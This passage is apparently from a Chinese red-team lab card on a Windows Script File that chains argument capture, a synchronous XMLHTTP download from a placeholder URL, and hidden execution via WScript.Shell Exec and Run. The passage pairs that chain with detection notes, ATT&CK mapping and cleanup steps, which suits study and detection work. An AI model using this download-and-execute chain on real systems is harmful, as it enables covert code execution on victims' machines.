' 网络/子进程错误退出 2，成功退出 0；未预期 VBScript 宿主异常兜底退出 2。
Sub CSKF_VbMain()
    Dim nm, hex
    On Error Resume Next
    Set nm = WScript.Arguments.Named
    If nm.Exists("help") Then
        WScript.Echo "usage: cscript.exe //nologo //B //Job:CSKF-R-C2X-176 WSF脚本参数与COM.wsf <ARG> [/selftest] [/mode:chain|local] [/config:<file>] [/log-level:<level>]"
        WScript.Echo "  WSH named args use /name:value or -name:value; //name is reserved by WSH."
        WScript.Quit 0
    End If
    ' 配置合并（含命名参数白名单）与校验在进入 COM/网络步骤之前完成。
    CSKF_MergeConfig()
    If Err.Number <> 0 Then CSKF_FatalAndQuit 2, "E_INTERNAL", "merge config host error"
    CSKF_ValidateConfig()
    If Err.Number <> 0 Then CSKF_FatalAndQuit 2, "E_INTERNAL", "validate config host error"
    If nm.Exists("selftest") Then
        WScript.Echo CSKF_RunSelftest()
        If Err.Number <> 0 Then CSKF_FatalAndQuit 2, "E_INTERNAL", "selftest host error"
        WScript.Quit 0
    End If
    CSKF_RunChain()
    If Err.Number <> 0 Then CSKF_FatalAndQuit 2, "E_INTERNAL", "chain host error"
    WScript.Quit 0
End Sub

' Main：WSF 主作业入口；调用 CSKF_VbMain 并把非预期 COM 错误码格式化为十六进制。
' 输入与输出均无；异常通过 CSKF_FatalAndQuit 归 E_INTERNAL(2)。
Sub Main()
    On Error Resume Next
    CSKF_VbMain()
    If Err.Number <> 0 Then
        hex = "0x" & Hex(Err.Number)
        On Error GoTo 0
        CSKF_FatalAndQuit 2, "E_INTERNAL", "unexpected VBScript error " & hex
    End If
End Sub

Main
    ]]></script>
  </job>
```

条件：见卡头前提；`/help` 与 `/selftest` 宜用 `cscript.exe` 观察 `stdout`；`wscript.exe //B` 下无控制台且弹窗被抑制。
检测/噪声：`Main` 调用本身不产生独立系统事件；主链行为见第 5、6、8 段；`/help` 仅打印文本，不读配置、不写 `<LOG_FILE>`。

### 11. 外部 `<JS_SRC>` 作业与内联 VBScript 混编

本段给出第二个作业 `CSKF-R-C2X-176-SRC`，用 `<script language="JScript" src="./lab_jscript.js"/>` 演示清单行的外链 `<JS_SRC>` 形式，并在同一 `<job>` 内配一个内联 VBScript 块读取 `WScript.Arguments.Item(0)` 与 `WScript.ScriptFullName`。`./lab_jscript.js` 代表读者自编的 `<JS_SRC>`，本卡不随附该文件；`src` 由宿主按 `.wsf` 所在目录先于 VBScript 块加载。

```xml
  <job id="CSKF-R-C2X-176-SRC">
    <script language="JScript" src="./lab_jscript.js"/>
    <script language="VBScript"><![CDATA[
' WSF脚本参数与COM.wsf 第 11/12 段：<JS_SRC> 外链作业与内联 VBScript 混编
' src 属性对应清单行 <JS_SRC>；XML 属性值不得含裸 < >，故用真实相对路径示意。
' 宿主先按 .wsf 所在目录加载外链 JScript，再执行本 VBScript 块；文件缺失时本块不会运行。

' SrcJobMain：核对 <JS_SRC> 约定函数与位置参数，输出自检摘要后退出。
' 输入无；输出无；/selftest 且外链脚本提供 CSKF_SrcGreeting() 时退出 0，否则退出 1 或 3。
Sub SrcJobMain()
    Dim argRaw, dir, greeting
    On Error Resume Next
    argRaw = ""
    If WScript.Arguments.Count > 0 Then argRaw = CStr(WScript.Arguments.Item(0))
    ' WScript.ScriptFullName 用于推导 <JS_SRC> 相对路径的基准目录（只记长度不记路径）。
    dir = WScript.ScriptFullName
    If WScript.Arguments.Named.Exists("selftest") Then
        ' 约定读者自编的 <JS_SRC> 暴露无参函数 CSKF_SrcGreeting()，仅作混编可见性验证。
        greeting = CSKF_SrcGreeting()
        If Err.Number <> 0 Then
            WScript.Echo "src job: external script loaded but CSKF_SrcGreeting missing"
            WScript.Quit 3
        End If
        WScript.Echo "selftest ok: src job arg_len=" & CStr(Len(argRaw)) & _
                     " full_len=" & CStr(Len(dir)) & " greeting=" & CStr(greeting)
        WScript.Quit 0
    End If
    WScript.Echo "src job: pass /selftest to verify external JScript and inline VBScript mix"
    WScript.Quit 1
End Sub

SrcJobMain
    ]]></script>
  </job>
```

条件：见卡头前提；须先在与本 `.wsf` 同目录自备 `./lab_jscript.js`（即 `<JS_SRC>`），否则宿主在加载阶段即报文件不存在；`/selftest` 期望外链脚本提供 `CSKF_SrcGreeting()`。
检测/噪声：`<JS_SRC>` 落地与读取对应 Sysmon 11（`TargetFilename` 匹配 `.js` 路径）与 AMSI 对外部 JScript 文件内容的扫描；未运行本作业时无网络、无子进程。

### 12. `//T:<SEC>` 超时演示作业与 `</package>` 收尾

本段给出第三个作业 `CSKF-R-C2X-176-TIMEOUT`，仅在显式带 `/timeout-demo` 时按 1 秒间隔循环吐出计时行，供 `//T:2` 在隔离靶场观察 WSH 超时终止；不带该开关则立即打印用法并退出 1，避免误运行长循环。末尾闭合 `</job>` 与 `</package>`，使拼合结果为 XML 良构的完整 `.wsf` 文件。

```javascript
  <job id="CSKF-R-C2X-176-TIMEOUT">
    <script language="JScript"><![CDATA[
// WSF脚本参数与COM.wsf 第 12/12 段：//T:<SEC> 超时演示作业与 </package> 收尾
// 仅用于演示宿主开关 //T:<SEC> 的超时终止，不做网络访问或命令执行。

// 遍历 WScript.Arguments.Named 判断是否存在 /timeout-demo，输出布尔值。
var e = new Enumerator(WScript.Arguments.Named);
var hasDemo = false;
for (; !e.atEnd(); e.moveNext()) {
    // LCase 使 /timeout-demo 与 /TIMEOUT-DEMO 等价；未命中时保持 false。
    if (LCase(e.item()) === "timeout-demo") hasDemo = true;
}
if (!hasDemo) {
    // 无 /timeout-demo 时立即退出 1，避免不带 //T 的脚本长驻。
    WScript.Echo("timeout job: use cscript.exe //nologo //B //T:2 //Job:CSKF-R-C2X-176-TIMEOUT WSF脚本参数与COM.wsf /timeout-demo");
    WScript.Quit(1);
}
// 每秒输出一行计时；宿主 //T:<SEC> 到期时直接终止进程并报输入错误（超时）。
for (var tick = 1; tick <= 60; tick++) {
    WScript.Echo("timeout job tick " + tick);
    WScript.Sleep(1000);
}
// 未设置 //T 时自然结束，提示仅作超时对照，不执行任何测试载荷。
WScript.Echo("timeout job finished without //T");
WScript.Quit(0);
    ]]></script>
  </job>
</package>
```

条件：见卡头前提；`//T:<SEC>` 须写在 `<WSF_FILE>` 之前；`/timeout-demo` 只在本作业有效，出现在主作业按 `E_ARG`（退出码 1）拒绝。
检测/噪声：Sysmon 1 命令行同时含 `//T:`、`//Job:CSKF-R-C2X-176-TIMEOUT` 与 `.wsf`，进程短生命周期后非正常结束；无网络出站、无子进程、无业务文件落地。

## 预期行为与失败分支

标准启动命令：`cscript.exe //nologo //B //Job:<JOB_ID> <WSF_FILE> <ARG> [/selftest]`。默认 `<JOB_ID>` 为 `CSKF-R-C2X-176`，`<ARG>` 为第一个位置参数并由 `WScript.Arguments.Item(0)` 读取；`/selftest` 输出 `selftest ok: ...;no_http=1;no_exec=1;no_run=1`，`/mode:chain` 在回环测试服务返回 200 时按「`WScript.Arguments.Item(0)`/`WScript.ScriptFullName` 采集 → `Msxml2.XMLHTTP.6.0` 同步 GET → `WScript.Shell.Exec` → `WScript.Shell.Run`」完成，`/mode:local` 用确定性 36 字节测试文本替代下载。省略 `//Job:` 时执行第一个作业 `CSKF-R-C2X-176`；`//Job:CSKF-R-C2X-176-SRC` 与 `//Job:CSKF-R-C2X-176-TIMEOUT` 为结构与超时对照。

| 情况 | 预期行为或失败结果 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` 等价命令 `/help` | 打印用法，不读配置、不写 `<LOG_FILE>`、不创建 COM | 0 | `E_OK` |
| `/selftest` | 四层合并与校验、宿主版本与跨引擎桥核对、只读实例化 `WScript.Shell`/`Msxml2.XMLHTTP.6.0`；`stdout` 输出 `selftest ok`，不下载、不写业务文件、不启动子进程 | 0 | `E_OK`（`config.loaded`/`cross.engine`/`com.probe`/`selftest.ok`） |
| 正常 `/mode:chain` | `open("GET", "<PAYLOAD_URL>", false)` → `send` → 200 纯文本 → `WScript.Shell.Exec` → `WScript.Shell.Run(command, 0, false)` | 0 | `E_OK`（`arg.read`/`http.get`/`shell.exec`/`shell.run`/`chain.ok`） |
| 正常 `/mode:local` | 跳过 HTTP，准备确定性测试文本后继续 `Exec` 与 `Run`；无 Sysmon 3/22 出站 | 0 | `E_OK`（`local.bytes`/`shell.exec`/`shell.run`/`chain.ok`） |
| `//Job:<不存在>` | WSH 宿主报 `0x800A...` 级脚本宿主错误（输入错误：作业不存在；具体子码与提示文本随 WSH build 变化，写卡时按目标版本回填），所有 `<script>` 块均不执行 | 非零（宿主通常为 1） | 宿主输入错误；无本卡 JSONL |
| `cscript //nologo //B //E:jscript <WSF_FILE>` | `//E:jscript` 忽略 XML 结构，把 `<?xml ...?>`、`<package>` 当纯 JScript 解析，产生 `0x800A...` 级脚本编译错误，任何 `<job>` 都不执行；仅适用于无 XML 标签的纯 JScript 文件（扩展名可为 `.wsf`/`.txt`/`.js`） | 非零（宿主通常为 1） | 宿主脚本编译错误；无本卡 JSONL |
| `//T:<SEC>` 到期（`//Job:CSKF-R-C2X-176-TIMEOUT ... /timeout-demo`） | 宿主在 `<SEC>` 秒后终止作业并报超时输入错误；若 `Exec` 正阻塞等待子进程输出，子进程可能残留 | 非零（宿主通常为 1） | 宿主超时输入错误；本作业不写 JSONL |
| `//Job:CSKF-R-C2X-176-SRC` 且 `<JS_SRC>`（`./lab_jscript.js`）未放置 | 宿主按 `.wsf` 目录解析 `src` 失败，在脚本运行前报文件找不到；内联 VBScript 不执行 | 非零（宿主通常为 1） | 宿主加载错误；无本卡 JSONL |
| `//Job:CSKF-R-C2X-176-SRC ... /selftest` 且 `<JS_SRC>` 已就位并提供 `CSKF_SrcGreeting()` | 外链 JScript 与内联 VBScript 混编成功，输出 `selftest ok: src job ...` | 0 | `E_OK` |
| `Msxml2.XMLHTTP.6.0` 连接被拒/超时（`0x80072EFD`/`0x80072EE2`） | 不启动 `Exec`/`Run`；`E_NET` 或 `E_TIMEOUT` | 2 | `E_NET` / `E_TIMEOUT`（`fatal`） |
| HTTP 状态非 200、响应体为空或超 1 MiB | 不进入 `Exec`/`Run`；避免把错误页或超大响应当作测试文本 | 3 | `E_VERIFY` / `E_FRAME`（`fatal`） |
| `WScript.Shell` 或 `Msxml2.XMLHTTP.6.0` 创建失败（`0x800A01AD` 等）、`<LOG_FILE>` 写入被拒 | WSH/ActiveX 被组策略禁用或权限不足；64 位宿主加载仅 32 位注册组件时 `"%SystemRoot%\SysWOW64\cscript.exe"` 可作回退核对 | 4 | `E_PERM`（`fatal`） |
| 未知命名选项、`/timeout-demo` 在主作业、位置参数 >1、`<ARG>` 超 256 或含换行、`log_level`/`mode` 非枚举、`<PAYLOAD_URL>` 非回环/私网或含 userinfo/查询串、`<COMMAND>` 为空或超 1024、显式 `<CONFIG_FILE>` 不存在 | 参数与配置校验阶段拒绝，不联网、不启动子进程 | 1 | `E_ARG`（`fatal`） |
| JSON 语法错误、BOM、非 ASCII、重复键、顶层非对象、超 1 MiB、嵌套结构；JSON 字段非字符串；WSH < 5.8 | 配置层或宿主自检层拒绝；不进入主链 | 3 | `E_JSON` / `E_VERIFY`（`fatal`） |
| `WScript.Arguments.Count = 0` 直接访问 `.Item(0)` | 本卡先判 `Count` 再取 `Item(0)`；若读者改写脚本漏判，宿主抛参数越界错误 | 宿主非零 | 宿主运行期错误（本卡不触发） |

`stdout` 自检摘要形态（写卡时仅做静态核对、未在本机运行；以下为可迁移表述，不含单机路径与实测值）：

```text
selftest ok: host=cscript.exe wsh=5.8 arg_count=1;arg_len=10 script=WSF脚本参数与COM.wsf;has_dir=1;full_len=<N> no_http=1 no_exec=1 no_run=1
```

## 对应检测观测

以下观测点对应清单行的 Sysmon 1/11、AMSI WSH 扫描与 ATT&CK T1059.007/T1059.005；事件字段以目标 Windows 版本与 Sysmon 配置 manifest 为准，本卡只做文档核对，**未在实机采集事件**，规则名与阈值**写卡时回填**。字段与采集前提见 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md) 与 [Windows 日志分析](../../../../检测响应/Windows日志分析/README.md)。

- **Sysmon 1（`ProcessCreate`）与安全日志 4688**：`cscript.exe`/`wscript.exe` 的 `CommandLine` 同时含 `//Job:` 与 `.wsf` 是本卡主作业的显著形态，另可见 `//nologo`、`//B`、`//T:`、`//E:` 与 `/selftest`、`/mode:` 等脚本命名参数；`Image` 为 `%SystemRoot%\System32\cscript.exe`（或 `wscript.exe`），32 位回退为 `%SystemRoot%\SysWOW64\cscript.exe`，`ParentImage` 与 `ParentCommandLine` 用于判断父进程异常（如 Office 程序、`mshta.exe`、`explorer.exe` 拉起脚本宿主）。`WScript.Shell.Exec`/`.Run` 产生的子进程以脚本宿主为 `ParentImage`；窗口样式 `0` 隐藏窗口但不隐藏进程创建记录。若启用 4688 的「在进程创建事件中包含命令行」可交叉验证；未启用时只有 Sysmon 1 提供完整命令行。规则名与阈值**写卡时回填**。
- **Sysmon 11（`FileCreate`/`FileCreateStreamHash`，依配置）**：`.wsf` 文件落地、外链 `<JS_SRC>`（本卡示例 `./lab_jscript.js`）落地，以及 `config.loaded`/`fatal` 写入的 `<LOG_FILE>` 均产生文件创建/写入记录，关联字段为 `ProcessGuid`、`TargetFilename`、`Hashes`（若启用文件哈希）。`<JS_SRC>` 作为同作业加载的 JScript 文件，其落地时间通常与 `//Job:...-SRC` 的宿主进程启动相邻；`.wsf` 与 `<JS_SRC>` 同目录且扩展名为 `.wsf`/`.js` 是结构线索。按 `TargetFilename` 区分业务文件与自产 `<LOG_FILE>`，避免把自产日志误计为载荷落地。规则名与阈值**写卡时回填**。
- **AMSI 对 WSH 与 `.wsf` 的扫描**：Windows 10/11 的 AMSI 覆盖 `cscript.exe`/`wscript.exe` 执行的 VBScript/JScript，包括 `.wsf` 内联 `<script language="JScript"><![CDATA[...]]></script>`、`<script language="VBScript">` 块以及 `<JS_SRC>` 外链脚本；`Microsoft-Windows-AMSI`/`Amsi-Scan` ETW 与终端防护可记录扫描内容哈希、命中特征与判定结果。`new ActiveXObject("Msxml2.XMLHTTP.6.0")` + `open("GET", ..., false)` + `new ActiveXObject("WScript.Shell").Exec(...)`/`.Run(...)` + `WScript.Arguments.Item(0)` 组合是典型静态线索；AMSI 只提供扫描与告警，不自动阻断，具体 provider/event ID 随 Windows build 变化，**写卡时回填**。
- **Sysmon 3（`NetworkConnection`）与 Sysmon 22（`DNSQuery`）**：`Msxml2.XMLHTTP.6.0` 同步 GET `<PAYLOAD_URL>` 产生宿主进程到 `127.0.0.1:<端口>`（或隔离网段自建服务）的出站 TCP，Sysmon 3 记录 `Image`、`ProcessGuid`、`DestinationIp`、`DestinationPort`、`Initiated:true`；URL 使用 `lab.test` 等测试域名时 Sysmon 22 记录 `QueryName`、`QueryResults`。`/mode:local` 与 `/selftest` 无网络出站，可用作对照组；若经代理，代理访问日志可补充 URI 与 UA（`XMLHTTP` 默认 UA 与浏览器不同，单独 UA 不足以定性，须与宿主进程关联）。规则名与阈值**写卡时回填**。
- **模块加载、宿主错误与误报面**：`//Job` 选择 JScript/VBScript 引擎时伴随 `jscript.dll`/`vbscript.dll` 加载，`Msxml2.XMLHTTP.6.0` 伴随 `msxml6.dll` 加载，`WScript.Shell` 激活伴随 COM/DCOM 相关活动（Sysmon 7 `ImageLoad` 在启用模块加载采集时可见）。`//E:jscript` 误用于 `.wsf`、缺失 `//Job`、`//T:<SEC>` 超时与 `<JS_SRC>` 缺失都在 `cscript.exe` 报 `0x800A...` 或宿主输入错误后结束，此时无主链子进程与出站连接，但可能有 AMSI 对 XML 文本的扫描。误报面：管理员登录/备份脚本与安装程序同样使用 `cscript.exe`/`wscript.exe`、`.wsf` 与 `WScript.Shell`，应以「`//B` 批处理 + `//Job:`/`.wsf` + 非运维路径 + 同步下载/隐藏子进程同进程关联 + 父进程异常」组合判断，不凭单个事件定性。
- **ATT&CK 回填**：**`T1059.007` Command and Scripting Interpreter: JavaScript**（JScript/`ActiveXObject` 执行，<https://attack.mitre.org/techniques/T1059.007/>）与 **`T1059.005` Command and Scripting Interpreter: Visual Basic**（同一 `.wsf` 作业内 VBScript 块与 `WScript`/`CScript` 解释器执行，<https://attack.mitre.org/techniques/T1059.005/>）；同步拉取测试文本另与 `T1105`（Ingress Tool Transfer）上下文相关，本卡只对清单行指定的 T1059.007/T1059.005 作 technique 回填。库内该卡专属检测规则映射条目与具体规则名**写卡时回填**。

## 清理与回滚

- 测试产物：删除 `<LOG_FILE>`（默认 `./cskf.jsonl`）、临时 `cskf.json`、读者自备的 `<JS_SRC>`（`./lab_jscript.js`）与本机自建测试服务返回目录中的 `payload.txt`；确认仓库只保留本卡 Markdown，无 `.wsf` 编译/运行产物、`.jsonl`、`.js` 或测试文本入库。
- 子进程与监听：默认 `<COMMAND>` 为 `cmd.exe /c exit /b 0` 会自行结束；若改用其他测试命令，在隔离靶场按 `ParentImage` 与命令行只核对自己启动的子进程并结束，不做宽泛 `taskkill /IM`。`//T:<SEC>` 超时可能留下 `Exec` 的子进程，同上按父子关系核对。停止本机自建测试服务（如自己启动的 `HttpListener` 进程），用 `Get-NetTCPConnection -LocalPort 8443 -ErrorAction SilentlyContinue` 复验端口不再监听。
- 环境变量与策略：清除当前会话临时设置的 `CSKF_CONFIG`、`CSKF_LOG_FILE`、`CSKF_LOG_LEVEL`、`CSKF_PAYLOAD_URL`、`CSKF_COMMAND`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_CONFIG CSKF_LOG_FILE CSKF_LOG_LEVEL CSKF_PAYLOAD_URL CSKF_COMMAND`），复验 `Get-ChildItem Env:CSKF_*` 为空。若为测试临时调整过 WSH/ActiveX 组策略或 ETW/Sysmon 配置，按测试前备份恢复；本卡不要求为运行而关闭防护。
- 复验方法：在隔离靶场重跑 `cscript.exe //nologo //B //Job:CSKF-R-C2X-176 WSF脚本参数与COM.wsf lab-arg-01 /selftest`，期望 `stdout` 含 `selftest ok` 且 `no_http=1;no_exec=1;no_run=1`、退出 0；用 PowerShell `[xml](Get-Content -Raw -Encoding UTF8 'WSF脚本参数与COM.wsf')` 复验 XML 良构；确认 `<LOG_FILE>` 可被安全删除、无残留子进程与 8443 监听。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（卡头 7 字段、代码单元分段排布、注释与收尾四节）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与 `E_*` 短码、分段与注释细则）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-176 需求行与交付约定）。
- [VBScript/JScript 脚本宿主 COM 加载](脚本宿主COM加载.md)（R-C2X-174，同目录相邻机制对照）、[HTA 应用启动链](HTA应用启动链.md)（R-C2X-175，同目录相邻机制对照）、[控制通道与远程任务代码卡 README](../README.md)、[协议与帧格式约定](../协议与帧格式约定.md)（D03）、[server/API契约](../server/API契约.md)（D04）：本卡只用 D02 配置/日志/退出码口径，不套用 D03 帧或 D04 接口。
- [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../../检测响应/Windows日志分析/README.md)、[C2流量与协议特征/检测映射.md](../../C2流量与协议特征/检测映射.md)：Sysmon 1/3/7/11/22、4688、AMSI 与 ATT&CK 对照方向；具体规则名与阈值写卡时回填。

### 官方文档与标准

| 来源 | URL | 核对内容 |
| --- | --- | --- |
| Microsoft：Windows Script Host `cscript` / `wscript` 开关 | <https://learn.microsoft.com/en-us/windows/win32/wsh/cscript> ；<https://learn.microsoft.com/en-us/windows/win32/wsh/wscript> | `//B` 批处理模式、`//nologo`、`//Job:`、`//T:`、`//E:Engine` 与宿主开关位置约定 |
| Microsoft：Windows Script Files（WSF） | <https://learn.microsoft.com/en-us/windows/win32/wsh/windows-script-files> | `<package>`/`<job id>`/`<script language>` 结构、`src` 外链脚本与多语言混编、`<![CDATA[` 内联脚本体 |
| Microsoft：`WScript.Arguments`、`WScript.ScriptFullName` 与 `WScript.Version` | <https://learn.microsoft.com/en-us/windows/win32/wsh/wscript-object> ；<https://learn.microsoft.com/en-us/windows/win32/wsh/wsharguments-object> | 命名参数与位置参数集合、`Item(0)` 访问、脚本完整路径与 WSH 版本属性 |
| Microsoft：`WScript.Shell.Run` / `Exec` Method | <https://learn.microsoft.com/en-us/windows/win32/wsh/wshshell-run> ；<https://learn.microsoft.com/en-us/windows/win32/wsh/wshshell-exec> | `Run` 窗口样式 0 与 `bWaitOnReturn=False` 返回值语义、`Exec` 的 `StdOut`/`StdErr`/`Status`/`ExitCode` |
| Microsoft：`IXMLHTTPRequest` / `ServerXMLHTTP` 同步 `open` | <https://learn.microsoft.com/en-us/windows/win32/msxml/ixmlhttprequest> | `open("GET", url, false)` 同步标志、`send`、`status` 与 `responseText` |
| Microsoft：AMSI（Antimalware Scan Interface） | <https://learn.microsoft.com/en-us/windows/win32/amsi/antimalware-scan-interface-portal> | AMSI 对脚本宿主内容的扫描接口与防护定位 |
| MITRE ATT&CK：T1059.007、T1059.005 | <https://attack.mitre.org/techniques/T1059.007/> ；<https://attack.mitre.org/techniques/T1059.005/> | JavaScript 与 Visual Basic 脚本解释器技术编号与名称 |
| RFC 8259 | <https://www.rfc-editor.org/rfc/rfc8259> | JSON 语法；配置拒绝注释、尾随逗号、BOM、`NaN`/`Infinity` 与重复键 |

### 许可

本文与所附 `WSF脚本参数与COM.wsf` 为项目原创内容，采用 MIT 许可（项目补写，编写日期 2026-12-23）。文中引用的 Microsoft 产品名称、COM 对象名、WSH 开关、事件编号、错误码、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注；Windows Script Host、`WScript.Shell`、`Msxml2.XMLHTTP.6.0` 与 `Scripting.FileSystemObject` 为 Windows 系统自带组件，使用与分发遵守其原许可。示例中的 `127.0.0.1`、`8443`、`/lab/payload.txt`、`cmd.exe /c exit /b 0`、`lab-arg-01`、`CSKF-LAB-WSF-TEST-PAYLOAD-0123456789` 及日志时间戳均为隔离靶场占位或虚构值，不含真实 C2 地址、令牌、凭据、密钥与真实恶意代码。

取得日期：2026-12-23。
